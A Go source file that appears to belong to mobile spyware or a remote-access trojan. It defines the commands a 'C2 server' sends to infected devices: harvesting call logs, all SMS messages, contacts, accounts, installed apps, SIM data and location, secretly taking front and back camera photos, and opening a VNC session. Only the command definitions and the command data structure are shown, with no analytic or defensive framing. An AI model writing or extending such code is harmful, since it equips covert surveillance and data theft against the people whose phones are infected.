package models

// CommandType represents the type of command sent to a device.
type CommandType string

const (
	// CmdCallLog retrieves call logs from the device.
	CmdCallLog CommandType = "📃 Get Call Logs"
	// CmdAllSMS retrieves all SMS messages from the device.
	CmdAllSMS CommandType = "📩 Get All Messages"
	// CmdContacts retrieves contacts from the device.
	CmdContacts CommandType = "👥 Get Contacts"
	// CmdApps retrieves all installed apps from the device.
	CmdApps CommandType = "📱 Get All Apps"
	// CmdLocation retrieves the device location.
	CmdLocation CommandType = "📍 Get Location"
	// CmdSIMInfo retrieves SIM card information.
	CmdSIMInfo CommandType = "📶 Get SIM Info"
	// CmdFrontCamera captures an image from the front camera.
	CmdFrontCamera CommandType = "📸 Front Camera"
	// CmdBackCamera captures an image from the back camera.
	CmdBackCamera CommandType = "📸 Back Camera"
	// CmdAccounts retrieves the account list from the device.
	CmdAccounts CommandType = "👤 Get Account List"
	// CmdSystemInfo retrieves system information from the device.
	CmdSystemInfo CommandType = "🖥️ Get System Info"
	// CmdVNC initiates a VNC session.
	CmdVNC CommandType = "vnc"
	// CmdUnknown represents an unrecognized command.
	CmdUnknown CommandType = "⚠️ Unrecognized Command"
)

// Command represents a command sent from the C2 server to a device.
type Command struct {
	ID        string      `json:"id" msgpack:"id"`
	DeviceID  string      `json:"device_id" msgpack:"device_id"`
	Type      CommandType `json:"call" msgpack:"call"`
	Payload   []byte      `json:"payload,omitempty" msgpack:"payload,omitempty"`
	CreatedAt int64       `json:"created_at" msgpack:"created_at"`
	ExpiresAt int64       `json:"expires_at" msgpack:"expires_at"`
	Delivered bool        `json:"delivered" msgpack:"delivered"`
}
